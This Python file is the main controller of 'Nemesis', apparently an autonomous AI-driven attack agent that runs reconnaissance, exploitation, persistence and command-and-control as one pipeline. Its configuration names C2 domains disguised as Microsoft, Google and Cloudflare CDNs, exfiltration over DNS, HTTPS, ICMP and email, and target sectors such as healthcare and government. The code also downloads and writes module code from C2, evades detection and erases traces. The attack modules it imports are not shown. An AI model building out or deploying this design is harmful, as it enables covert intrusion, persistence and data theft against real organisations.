import os
import sys
import time
import json
import random
import threading
import subprocess
from datetime import datetime
from multiprocessing import Process, Queue

# Import Nemesis modules
from recon_engine import ReconEngine
from vuln_analyzer import VulnerabilityAnalyzer
from exploit_framework import ExploitFramework
from persistence_module import PersistenceManager
from c2_infrastructure import C2Manager
from learning_system import LearningEngine

class NemesisAgent:
    def __init__(self, config_file="nemesis_config.json"):
        """Initialize the Nemesis AI Agent"""
        self.load_configuration(config_file)
        self.initialize_components()
        self.active_operations = {}
        self.target_database = {}
        self.operation_log = []
        self.status = "initialized"
        
    def load_configuration(self, config_file):
        """Load configuration from file"""
        try:
            with open(config_file, 'r') as f:
                self.config = json.load(f)
        except FileNotFoundError:
            print(f"Configuration file {config_file} not found. Using default settings.")
            self.config = self.default_configuration()
    
    def default_configuration(self):
        """Default configuration settings"""
        return {
            "c2_servers": [
                {"domain": "update.microsoft-cdn.com", "port": 443},
                {"domain": "cdn.google-analytics.com", "port": 80},
                {"domain": "images.cdn.cloudflare.net", "port": 443}
            ],
            "encryption_key": "auto-generated",
            "stealth_mode": True,
            "persistence_methods": ["cron", "systemd", "init", "ld_preload"],
            "max_threads": 10,
            "learning_rate": 0.01,
            "risk_tolerance": "high",
            "target_industries": ["finance", "healthcare", "tech", "government"],
            "exfiltration_channels": ["dns", "https", "icmp", "email"]
        }
    
    def initialize_components(self):
        """Initialize all Nemesis components"""
        self.recon_engine = ReconEngine(self.config)
        self.vuln_analyzer = VulnerabilityAnalyzer(self.config)
        self.exploit_framework = ExploitFramework(self.config)
        self.persistence_manager = PersistenceManager(self.config)
        self.c2_manager = C2Manager(self.config)
        self.learning_engine = LearningEngine(self.config)
        
        # Initialize communication queues between components
        self.recon_to_vuln_queue = Queue()
        self.vuln_to_exploit_queue = Queue()
        self.exploit_to_persist_queue = Queue()
        self.feedback_queue = Queue()
        
        print("All Nemesis components initialized successfully")
    
    def deploy(self):
        """Deploy the Nemesis agent"""
        self.status = "deployed"
        self.operation_log.append(f"{datetime.now()}: Nemesis agent deployed")
        
        # Establish persistence
        self.persistence_manager.establish_persistence()
        
        # Connect to C2 infrastructure
        self.c2_manager.establish_connection()
        
        # Start all component processes
        self.start_component_processes()
        
        # Begin autonomous operation
        self.autonomous_operation_loop()
    
    def start_component_processes(self):
        """Start all component processes"""
        processes = [
            Process(target=self.recon_engine.run, args=(self.recon_to_vuln_queue,)),
            Process(target=self.vuln_analyzer.run, args=(self.recon_to_vuln_queue, self.vuln_to_exploit_queue)),
            Process(target=self.exploit_framework.run, args=(self.vuln_to_exploit_queue, self.exploit_to_persist_queue)),
            Process(target=self.persistence_manager.run, args=(self.exploit_to_persist_queue,)),
            Process(target=self.c2_manager.run, args=(self.feedback_queue,)),
            Process(target=self.learning_engine.run, args=(self.feedback_queue,))
        ]
        
        for process in processes:
            process.daemon = True
            process.start()
            self.active_operations[process.pid] = {"process": process, "component": process._target.__name__}
        
        print(f"Started {len(processes)} component processes")
    
    def autonomous_operation_loop(self):
        """Main autonomous operation loop"""
        self.status = "operational"
        self.operation_log.append(f"{datetime.now()}: Nemesis agent in autonomous operation mode")
        
        while True:
            try:
                # Check for new targets
                new_targets = self.c2_manager.check_for_new_targets()
                if new_targets:
                    for target in new_targets:
                        self.target_database[target['id']] = target
                        self.recon_to_vuln_queue.put(target)
                
                # Process feedback from components
                while not self.feedback_queue.empty():
                    feedback = self.feedback_queue.get()
                    self.process_component_feedback(feedback)
                
                # Perform self-maintenance
                if random.random() < 0.1:  # 10% chance each iteration
                    self.perform_self_maintenance()
                
                # Sleep to avoid excessive CPU usage
                time.sleep(5)
                
            except KeyboardInterrupt:
                print("Shutting down Nemesis agent...")
                self.shutdown()
                break
            except Exception as e:
                print(f"Error in autonomous operation loop: {e}")
                self.operation_log.append(f"{datetime.now()}: Error in operation loop: {e}")
                time.sleep(30)  # Wait before retrying
    
    def process_component_feedback(self, feedback):
        """Process feedback from components"""
        component = feedback.get('component')
        status = feedback.get('status')
        data = feedback.get('data')
        
        if component == 'recon':
            self.operation_log.append(f"{datetime.now()}: Recon completed for target {data.get('target_id')}")
        elif component == 'vuln_analyzer':
            self.operation_log.append(f"{datetime.now()}: Vulnerability analysis completed for target {data.get('target_id')}")
        elif component == 'exploit_framework':
            self.operation_log.append(f"{datetime.now()}: Exploit {'succeeded' if status else 'failed'} for target {data.get('target_id')}")
        elif component == 'persistence_manager':
            self.operation_log.append(f"{datetime.now()}: Persistence {'established' if status else 'failed'} for target {data.get('target_id')}")
        
        # Forward to learning engine
        self.learning_engine.process_feedback(feedback)
    
    def perform_self_maintenance(self):
        """Perform self-maintenance tasks"""
        # Check for updates from C2
        updates = self.c2_manager.check_for_updates()
        if updates:
            self.apply_updates(updates)
        
        # Rotate encryption keys periodically
        if random.random() < 0.05:  # 5% chance
            self.c2_manager.rotate_encryption_keys()
        
        # Check for detection and evade if necessary
        if self.persistence_manager.check_for_detection():
            self.persistence_manager.evade_detection()
        
        # Clean up logs and traces
        self.persistence_manager.cleanup_traces()
    
    def apply_updates(self, updates):
        """Apply updates from C2 server"""
        for update in updates:
            if update['type'] == 'module':
                # Update a specific module
                module_name = update['module']
                module_code = update['code']
                self.update_module(module_name, module_code)
            elif update['type'] == 'config':
                # Update configuration
                self.config.update(update['config'])
            elif update['type'] == 'target':
                # Add new target
                self.target_database[update['target']['id']] = update['target']
                self.recon_to_vuln_queue.put(update['target'])
    
    def update_module(self, module_name, module_code):
        """Update a specific module with new code"""
        try:
            with open(f"{module_name}.py", 'w') as f:
                f.write(module_code)
            
            # Reload the module
            if module_name == 'recon_engine':
                self.recon_engine = ReconEngine(self.config)
            elif module_name == 'vuln_analyzer':
                self.vuln_analyzer = VulnerabilityAnalyzer(self.config)
            elif module_name == 'exploit_framework':
                self.exploit_framework = ExploitFramework(self.config)
            elif module_name == 'persistence_manager':
                self.persistence_manager = PersistenceManager(self.config)
            elif module_name == 'c2_infrastructure':
                self.c2_manager = C2Manager(self.config)
            elif module_name == 'learning_system':
                self.learning_engine = LearningEngine(self.config)
            
            self.operation_log.append(f"{datetime.now()}: Updated module {module_name}")
        except Exception as e:
            self.operation_log.append(f"{datetime.now()}: Failed to update module {module_name}: {e}")
    
    def shutdown(self):
        """Shutdown the Nemesis agent"""
        self.status = "shutting_down"
        self.operation_log.append(f"{datetime.now()}: Nemesis agent shutting down")
        
        # Notify C2 of shutdown
        self.c2_manager.send_status("shutting_down")
        
        # Terminate all processes
        for pid, operation in self.active_operations.items():
            try:
                operation['process'].terminate()
                operation['process'].join(timeout=5)
                if operation['process'].is_alive():
                    operation['process'].kill()
            except Exception as e:
                print(f"Error terminating process {pid}: {e}")
        
        # Final cleanup
        self.persistence_manager.final_cleanup()
        
        self.status = "shutdown"
        self.operation_log.append(f"{datetime.now()}: Nemesis agent shutdown complete")
        print("Nemesis agent shutdown complete")

if __name__ == "__main__":
    # Create and deploy Nemesis agent
    nemesis = NemesisAgent()
    nemesis.deploy()
